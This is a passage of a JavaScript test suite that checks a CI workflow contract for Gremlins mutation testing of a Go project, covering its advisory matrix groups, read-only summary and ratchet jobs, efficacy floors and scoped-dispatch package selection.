    # 45 minute budget: run 51670793095 was cancelled at the 20 minute\n            # cap while still working through ./internal/docker.\n            timeout_minutes: 45\n            packages: |\n              ./internal/docker|docker|93.48\n              ./internal/mcp|mcp|93.78\n              ./internal/metrics|metrics|90.00\n          - group: docker-compose\n            # MUT-COMPOSE-STACK-DOCKER: the compose stack's share of\n            # ./internal/docker runs in its own legs, split the same way as\n            # the gating matrix (scripts/ci/mutation-exclude-files.sh). Floor\n            # 0 until a full run measures the 6 extra mutators against it. The\n            # row's package floor is the gating leg's efficacy, and the\n            # coefficient is the gating leg's.\n            # All three attempts of run 53157031119 lost this job to runner\n            # shutdowns. Reuse edge's cgroup cap and worker limit to leave\n            # CPU and memory available to the runner.\n            floor: 0\n            workers: 2\n            timeout_minutes: 90\n            memory_max_gb: 10\n            packages: |\n              ./internal/docker|docker-compose|93.74|5\n          - group: docker-compose-txn\n            # MUT-COMPOSE-STACK-DOCKER: see docker-compose above.\n            floor: 0\n            timeout_minutes: 90\n            packages: |\n              ./internal/docker|docker-compose-txn|94.73|5\n          - group: docker-compose-runtime\n            # MUT-COMPOSE-STACK-DOCKER: see docker-compose above.\n            floor: 0\n            timeout_minutes: 90\n            packages: |\n              ./internal/docker|docker-compose-runtime|94.73|5\n          - group: misc-c\n            # Measured 92.86% in run 33901506579 (2026-09-04): killed 39,\n            # lived 3 summed across portwing, banner, config, log, pool and\n            # protocol.\n            #\n            # config needs the |40 coefficient too: run 46324624017 gathered\n            # its coverage in 160 ms, so the default budget (gather x 3) was\n            # under half a second and all 74 mutants TIMED OUT. That left the\n            # advisory entry unmeasured and the survivors record complete:false.\n            floor: 90\n            packages: |\n              ./cmd/portwing|portwing|100\n              ./internal/banner|banner|76.92\n              ./internal/config|config|97.75|40\n              ./internal/log|log|100\n              ./internal/pool|pool|50.00|40\n              ./internal/protocol|protocol|100|40\n",
      "",
    );
  assertMutationFailure(source, "the advisory job must be a matrix of package groups");
});

test("mutation contract rejects an advisory group that drops a package", () => {
  assertMutationFailure(
    workflow.replace("              ./internal/log|log|100\n", ""),
    "every package in the gating matrix must appear in exactly one advisory group",
  );
});

test("mutation contract rejects an advisory group that duplicates a package", () => {
  assertMutationFailure(
    workflow.replace(
      "              ./internal/protocol|protocol|100|40\n",
      "              ./internal/protocol|protocol|100|40\n              ./internal/server|server|84.74\n",
    ),
    "./internal/server appears in both 'server' and 'misc-c'",
  );
});

test("mutation contract rejects an advisory job that never checks the flag names", () => {
  assertMutationFailure(
    workflow.replace('          help_text="$(gremlins unleash --help)"\n', ""),
    "the advisory job must check the flag names against the binary",
  );
});

test("mutation contract rejects an advisory job that can pass having measured nothing", () => {
  assertMutationFailure(
    workflow.replace(
      `          if [ "${advisoryMutants}" -eq 0 ]; then`,
      "          if false; then",
    ),
    "the advisory job must fail when the advisory mutators produce nothing",
  );
});

test("mutation contract rejects an advisory job that reports a report-less success as unavailable", () => {
  const zeroMutantsBlock =
    '            if [ ! -f "' +
    advisoryReportVar +
    '" ]; then\n' +
    '              echo "advisory: ' +
    advisoryNameVar +
    ' produced no mutants of any advisory type; recording zero-mutants"\n' +
    '              headline_rows+=("| \\`' +
    advisoryPackageVar +
    '\\` | 0 | 0 | 0 | 0 | n/a |")\n' +
    '              mutator_rows+=("| \\`' +
    advisoryPackageVar +
    '\\` | 0 | 0 | 0 | 0 | 0 | 0 |")\n' +
    "              continue\n" +
    "            fi\n\n";
  assertMutationFailure(
    workflow.replace(zeroMutantsBlock, ""),
    "the advisory job must treat a report-less success as zero mutants, not unavailable",
  );
});

test("mutation contract rejects an advisory job that folds not_covered into the unmeasured guard", () => {
  const foldedGuard = `if [ "${advisoryMutantCountVar}" -gt 0 ] && [ "${killedPlusLivedPlusNotCovered}" -eq 0 ]; then`;
  assertMutationFailure(
    workflow.replace(advisoryUnmeasuredGuard, foldedGuard),
    "the advisory job's unmeasured guard must sum only killed and lived, not not_covered",
  );
});

// PW-6.8's split, applied a second time: the summary job that assembles the
// matrix legs' rows must stay read-only and must never re-run what the legs
// already ran, or the point of splitting the job is undone by the job that
// puts it back together.
test("mutation contract rejects a missing advisory summary job", () => {
  assertMutationFailure(
    workflow.replace("  mutation-advisory-summary:\n", "  mutation-advisory-summary-disabled:\n"),
    "the advisory summary job is missing",
  );
});

test("mutation contract rejects an advisory summary job that stops needing the matrix", () => {
  assertMutationFailure(
    workflow.replace("    needs: mutation-advisory\n", "    needs: []\n"),
    "the advisory summary job must need mutation-advisory",
  );
});

test("mutation contract rejects an advisory summary job that only runs on success", () => {
  const source = workflow.replace(
    "    needs: mutation-advisory\n    if: always() && inputs.packages == ''\n",
    "    needs: mutation-advisory\n",
  );
  assertMutationFailure(
    source,
    "the advisory summary job must run even if a leg failed, and skip a scoped run",
  );
});

test("mutation contract rejects an advisory summary job with a write scope", () => {
  const source = workflow.replace(
    "  mutation-advisory-summary:\n    name: \"Quality: Gremlins advisory mutators summary\"\n    needs: mutation-advisory\n    if: always() && inputs.packages == ''\n    runs-on: ubuntu-26.04\n    timeout-minutes: 15\n\n    permissions:\n      contents: read\n",
    "  mutation-advisory-summary:\n    name: \"Quality: Gremlins advisory mutators summary\"\n    needs: mutation-advisory\n    if: always() && inputs.packages == ''\n    runs-on: ubuntu-26.04\n    timeout-minutes: 15\n\n    permissions:\n      contents: write\n",
  );
  assertMutationFailure(
    source,
    "the advisory summary job's permissions must be exactly contents: read",
  );
});

test("mutation contract rejects an advisory summary job that runs Go tooling", () => {
  const source = workflow.replace(
    "      - name: Download the advisory rows",
    "      - name: Setup Go\n        uses: actions/setup-go@b7ad1dad31e06c5925ef5d2fc7ad053ef454303e  # v7.0.0\n        with:\n          go-version-file: go.mod\n\n      - name: Download the advisory rows",
  );
  assertMutationFailure(
    source,
    "the advisory summary job must not run 'actions/setup-go'; it only assembles rows the legs already computed",
  );
});

test("mutation contract rejects an advisory summary job that stops downloading every leg", () => {
  // Anchored on the trailing "path: rows" rather than the bare pattern
  // line: PW-2.5's history job downloads the same artifact pattern into
  // "path: advisory", and a bare-pattern replace would silently hit that
  // occurrence first since it now comes earlier in the file.
  assertMutationFailure(
    workflow.replace(
      `          pattern: mutation-advisory-*-${githubRunId}\n          path: rows\n`,
      `          pattern: mutation-advisory-server-${githubRunId}\n          path: rows\n`,
    ),
    "the advisory summary job must download every leg's rows artifact",
  );
});

// `cat rows/*/... || true` reads a missing group's rows file the same way it
// reads an empty one: silently. A leg killed before it could upload (the
// runner's CPU-shutdown signal PW-6.8 documents on the matrix above) must
// turn this job red, not leave the table quietly short one group.
test("mutation contract rejects an advisory summary job that drops its group inventory", () => {
  assertMutationFailure(
    workflow.replace(
      "          ADVISORY_GROUP_PACKAGES: |\n",
      "          ADVISORY_GROUP_PACKAGES_RENAMED: |\n",
    ),
    "the advisory summary job must declare ADVISORY_GROUP_PACKAGES",
  );
});

test("mutation contract rejects an advisory summary job whose group inventory drifts from the matrix", () => {
  // Anchored on the preceding "ADVISORY_GROUP_PACKAGES: |" key: the
  // "server|./internal/server" line by itself is no longer unique in the
  // file once PW-2.5's history job carries the same pair in its own
  // MUTATION_PACKAGES block.
  assertMutationFailure(
    workflow.replace(
      "          ADVISORY_GROUP_PACKAGES: |\n            server|./internal/server\n",
      "          ADVISORY_GROUP_PACKAGES: |\n            server|./internal/serverx\n",
    ),
    "the advisory summary job's ADVISORY_GROUP_PACKAGES must match the advisory matrix's own groups and packages exactly",
  );
});

test("mutation contract rejects an advisory summary job that cannot notice a missing group", () => {
  const missingGroupsBlock =
    '          if [ "' +
    missingGroupsCount +
    '" -gt 0 ]; then\n            echo "::error::advisory legs produced no artifact for group(s): ' +
    missingGroupsList +
    '" >&2\n            exit 1\n          fi\n';
  assertMutationFailure(
    workflow.replace(missingGroupsBlock, ""),
    "the advisory summary job must fail when a group's leg never uploaded",
  );
});

test("mutation contract rejects a repo-root Gremlins config", () => {
  assertNoRootGremlinsConfig((name) => fs.existsSync(path.join(ROOT, name)));
  assert.throws(
    () => assertNoRootGremlinsConfig((name) => name === ".gremlins.yaml"),
    /would change every gating floor's mutator set/u,
  );
});

// PW-5.5's split, applied to the ratchet job: a proposal-only job that grows
// a real dependency on Go, Gremlins or git's write path has stopped being
// read-only in fact, whatever its `permissions:` block still claims.
test("mutation contract rejects a missing ratchet job", () => {
  assertMutationFailure(
    workflow.replace("  ratchet:\n", "  ratchet-disabled:\n"),
    "the mutation ratchet job is missing",
  );
});

test("mutation contract rejects a ratchet job that stops needing history", () => {
  assertMutationFailure(
    workflow.replace("    needs: [gremlins, history]\n", "    needs: [gremlins]\n"),
    "the ratchet job must need both gremlins and history",
  );
});

test("mutation contract rejects a ratchet job with a write scope", () => {
  const source = workflow.replace(
    "  ratchet:\n    name: \"Quality: Mutation floor ratchet proposal\"\n    needs: [gremlins, history]\n    if: always() && (github.event_name == 'schedule' || github.event_name == 'workflow_dispatch') && inputs.packages == ''\n    runs-on: ubuntu-26.04\n    timeout-minutes: 15\n\n    permissions:\n      contents: read\n",
    "  ratchet:\n    name: \"Quality: Mutation floor ratchet proposal\"\n    needs: [gremlins, history]\n    if: always() && (github.event_name == 'schedule' || github.event_name == 'workflow_dispatch') && inputs.packages == ''\n    runs-on: ubuntu-26.04\n    timeout-minutes: 15\n\n    permissions:\n      contents: write\n",
  );
  assertMutationFailure(source, "the ratchet job's permissions must be exactly contents: read");
});

test("mutation contract rejects a ratchet job that runs Gremlins itself", () => {
  const source = workflow.replace(
    "      - name: Propose floor ratchets\n        run: |\n          set -euo pipefail\n",
    '      - name: Propose floor ratchets\n        run: |\n          set -euo pipefail\n          gremlins unleash --tags="" ./internal/edge\n',
  );
  assertMutationFailure(source, "the ratchet job must not run 'gremlins unleash'; it only reads");
});

test("mutation contract rejects a ratchet job that hardcodes a ratchet parameter", () => {
  const source = workflow.replace(
    "          set -euo pipefail\n          ./scripts/ci/mutation-ratchet.sh records quality-history/mutation.jsonl mutation-ratchet-proposal.json\n",
    '          set -euo pipefail\n          min_gain="2.0"\n          ./scripts/ci/mutation-ratchet.sh records quality-history/mutation.jsonl mutation-ratchet-proposal.json\n',
  );
  assertMutationFailure(
    source,
    "the ratchet job's run steps must not hardcode a floating-point literal; ratchet parameters live in scripts/ci/mutation-ratchet.sh",
  );
});

// The other half of PW-6.1. The workflow tests above prove the gate is wired
// in; these prove it actually rejects a below-floor measurement, which is the
// thing Gremlins' own threshold flags silently stopped doing.
test("mutation contract rejects a docker leg that stops scoping itself by file", () => {
  assertMutationFailure(
    workflow.replace(
      '              docker_excludes="$(scripts/ci/mutation-exclude-files.sh "${{ matrix.name }}")"\n              gremlins_args+=(--exclude-files "${docker_excludes}")\n',
      "",
    ),
    "the docker legs must scope themselves with scripts/ci/mutation-exclude-files.sh",
  );
});

test("mutation contract rejects an advisory docker leg that stops scoping itself by file", () => {
  assertMutationFailure(
    workflow.replace(
      '                docker_excludes="$(scripts/ci/mutation-exclude-files.sh "${name}")"\n                scope_args+=(--exclude-files "${docker_excludes}")\n',
      "",
    ),
    "the advisory docker legs must scope themselves with scripts/ci/mutation-exclude-files.sh",
  );
});

test("mutation contract rejects a dropped docker leg", () => {
  assertMutationFailure(
    workflow.replace(
      "          - name: docker-compose-runtime\n            package: ./internal/docker\n",
      "          - name: docker-compose-runtime\n            package: ./internal/mcp\n",
    ),
    "the docker package must be measured by exactly its documented legs",
  );
});

test("mutation contract rejects a docker leg that loses its job budget", () => {
  assertMutationFailure(
    workflow.replace(
      "            timeout_minutes: 120\n            timeout_coefficient: 5\n",
      "            timeout_coefficient: 5\n",
    ),
    "docker-compose job budget",
  );
});

test("mutation contract rejects a compose leg that drops its timeout coefficient", () => {
  assertMutationFailure(
    workflow.replace(
      "            timeout_minutes: 120\n            timeout_coefficient: 5\n",
      "            timeout_minutes: 120\n",
    ),
    "docker-compose timeout coefficient",
  );
});

test("mutation contract rejects a compose leg whose measured floor is weakened", () => {
  assertMutationFailure(
    workflow.replace(
      "            timeout_coefficient: 5\n            efficacy: 93.74\n            mcover: 94.28\n",
      "            timeout_coefficient: 5\n            efficacy: 80\n            mcover: 94.28\n",
    ),
    "docker-compose efficacy floor is weakened",
  );
});

test("mutation contract rejects an advisory compose group that loses its job budget", () => {
  assertMutationFailure(
    workflow.replace(
      "            workers: 2\n            timeout_minutes: 90\n",
      "            workers: 2\n",
    ),
    "docker-compose must set its advisory job budget",
  );
});

test("mutation contract rejects an advisory compose group that loses its worker limit", () => {
  assertMutationFailure(
    workflow.replace(
      "            workers: 2\n            timeout_minutes: 90\n",
      "            timeout_minutes: 90\n",
    ),
    "the docker-compose advisory group must use two workers",
  );
});

test("mutation contract rejects an advisory compose group that loses its resource cap", () => {
  assertMutationFailure(
    workflow.replace(
      "            timeout_minutes: 90\n            memory_max_gb: 10\n",
      "            timeout_minutes: 90\n",
    ),
    "the docker-compose advisory group must use the 10 GB cap and CPU quota",
  );
});

test("mutation contract rejects an advisory compose row that drops its timeout coefficient", () => {
  assertMutationFailure(
    workflow.replace(
      "./internal/docker|docker-compose|93.74|5",
      "./internal/docker|docker-compose|93.74",
    ),
    "docker-compose's advisory row must carry the timeout coefficient the advisory group requires",
  );
});

function runGate(report, efficacyFloor, mcoverFloor) {
  const dir = fs.mkdtempSync(path.join(os.tmpdir(), "mutation-gate-"));
  try {
    const reportPath = path.join(dir, "report.json");
    if (report !== null) fs.writeFileSync(reportPath, report);
    return spawnSync("bash", [GATE, reportPath, String(efficacyFloor), String(mcoverFloor)], {
      encoding: "utf8",
    });
  } finally {
    fs.rmSync(dir, { recursive: true, force: true });
  }
}

// auth's real numbers. Its floors were copied from Gremlins' two-decimal
// report, so a gate comparing full JSON precision would reject the very run
// the floors came from.
const authReport = JSON.stringify({
  test_efficacy: 79.16666666666666,
  mutations_coverage: 97.95918367346938,
  mutants_killed: 76,
  mutants_lived: 20,
  mutants_not_covered: 2,
});

test("mutation gate passes a package sitting exactly on its floor", () => {
  const result = runGate(authReport, 79.17, 97.96);
  assert.equal(result.status, 0, result.stderr);
});

test("mutation gate fails a package below its efficacy floor", () => {
  const result = runGate(authReport, 79.18, 97.96);
  assert.equal(result.status, 1);
  assert.match(result.stderr, /test efficacy 79\.17% is below its floor of 79\.18%/u);
});

test("mutation gate fails a package below its mutator coverage floor", () => {
  const result = runGate(authReport, 79.17, 97.97);
  assert.equal(result.status, 1);
  assert.match(result.stderr, /mutator coverage 97\.96% is below its floor of 97\.97%/u);
});

test("mutation gate fails when every mutant timed out", () => {
  // internal/protocol's shape before PW-6.2: five TIMED OUT mutants, which
  // Gremlins scores 0.00/0.00 as though it had measured something.
  const report = JSON.stringify({
    test_efficacy: 0,
    mutations_coverage: 0,
    mutants_killed: 0,
    mutants_lived: 0,
    mutants_not_covered: 0,
  });
  const result = runGate(report, 100, 100);
  assert.equal(result.status, 1);
  assert.match(result.stderr, /no mutant returned a KILLED or LIVED verdict/u);
});

test("mutation gate fails when Gremlins wrote no report", () => {
  const result = runGate(null, 0, 0);
  assert.equal(result.status, 1);
  assert.match(result.stderr, /Gremlins wrote no report/u);
});

test("mutation gate fails on an unreadable report rather than passing it", () => {
  const result = runGate("not json", 0, 0);
  assert.equal(result.status, 1);
  assert.match(result.stderr, /not a readable Gremlins JSON report/u);
});

test("mutation gate rejects a floor that is not a number", () => {
  const result = runGate(authReport, "notafloor", 0);
  assert.equal(result.status, 2);
  assert.match(result.stderr, /is not a plain decimal percentage/u);
});

test("scoped dispatch selects every package when the input is empty", () => {
  const result = runScopeStep(workflow, "");
  assert.equal(result.status, 0, result.stderr);
  assert.equal(result.output, "selected=all\n");
});

test("scoped dispatch rejects input containing only separators", () => {
  for (const requested of ["   ", " , ", "\t", ",,,", " \r\n , "]) {
    const result = runScopeStep(workflow, requested);
    assert.equal(result.status, 1, result.stderr);
    assert.match(result.stdout, /::error::The packages input must list at least one package/u);
    assert.equal(result.output, "");
  }
});

test("scoped dispatch selects only the listed directories", () => {
  const cases = new Map([
    ["internal/sandbox", "selected=|./internal/sandbox|\n"],
    ["./internal/sandbox", "selected=|./internal/sandbox|\n"],
    ["internal/sandbox,internal/auth", "selected=|./internal/sandbox|./internal/auth|\n"],
    ["internal/sandbox,\ninternal/auth", "selected=|./internal/sandbox|./internal/auth|\n"],
    ["internal/sandbox\r\ninternal/auth", "selected=|./internal/sandbox|./internal/auth|\n"],
    [
      " internal/sandbox  internal/auth ,internal/sandbox ",
      "selected=|./internal/sandbox|./internal/auth|\n",
    ],
    ["internal/adapter", "selected=|./internal/adapter|\n"],
    ["cmd/portwing", "selected=|./cmd/portwing|\n"],
  ]);
  for (const [requested, expected] of cases) {
    const result = runScopeStep(workflow, requested);
    assert.equal(result.status, 0, `${requested}: ${result.stderr}`);
    assert.equal(result.output, expected, requested);
  }
});

test("scoped dispatch rejects an unknown package and names the valid ones", () => {
  for (const requested of [
    "internal/nope",
    "internal/sandbox,internal/nope",
    "internal/sandbox,\ninternal/nope",
    "internal",
    "internal/*",
    "sandbox",
    "internal/sandbox/..",
  ]) {
    const result = runScopeStep(workflow, requested);
    assert.notEqual(result.status, 0, `${requested} must be rejected`);
    assert.match(result.stdout, /::error::Unknown package/u, requested);
    assert.match(result.stderr, /\.\/internal\/sandbox/u, requested);
    assert.equal(result.output, "", `${requested} must select nothing`);
  }
});

test("scoped dispatch contract rejects sharing the full run's concurrency group", () => {
  assertMutationFailure(
    workflow.replace(mutationConcurrencyScope, ""),
    "scoped dispatches must have a separate concurrency group",
  );
});

test("scoped dispatch contract rejects a history path that ignores the input", () => {
  const gated = "&& inputs.packages == ''";
  for (const [needle, message] of [
    [
      "    needs: [gremlins, history]\n    if: always() && (github.event_name == 'schedule' || github.event_name == 'workflow_dispatch') && inputs.packages == ''\n",
      "the ratchet job must not run for a scoped dispatch",
    ],
    [
      "    needs: [gremlins, mutation-advisory]\n    if: always() && (github.event_name == 'schedule' || github.event_name == 'workflow_dispatch') && inputs.packages == ''\n",
      "the history job must not run for a scoped dispatch",
    ],
  ]) {
    assert.ok(workflow.includes(needle), needle);
    assertMutationFailure(workflow.replace(needle, needle.replace(` ${gated}`, "")), message);
  }
  assertMutationFailure(
    workflow.replace(
      "      - name: Record this package for the quality history\n        if: always() && (github.event_name == 'schedule' || github.event_name == 'workflow_dispatch') && inputs.packages == ''\n",
      "      - name: Record this package for the quality history\n        if: always() && (github.event_name == 'schedule' || github.event_name == 'workflow_dispatch')\n",
    ),
    "Record this package for the quality history must skip a scoped run",
  );
  assertMutationFailure(
    workflow.replace(
      "    if: inputs.packages == ''\n    runs-on: ubuntu-26.04\n    # Some groups set",
      "    runs-on: ubuntu-26.04\n    # Some groups set",
    ),
    "the advisory mutators must not run for a scoped dispatch",
  );
});

test("scoped dispatch contract rejects a gremlins step that ignores the selection", () => {
  assertMutationFailure(
    workflow.replace(
      "      - name: Setup Go\n        if: env.IN_SCOPE == 'true'\n",
      "      - name: Setup Go\n",
    ),
    "Setup Go must skip an unselected leg",
  );
});

test("scoped dispatch contract rejects a scope list that drifts from the matrix", () => {
  assertMutationFailure(
    workflow.replace(
      "            sandbox|./internal/sandbox\n        run: |\n          set -euo pipefail\n          set -f",
      "        run: |\n          set -euo pipefail\n          set -f",
    ),
    "the scope job's MUTATION_PACKAGES must match the gating matrix's own name|package set exactly",
  );
});
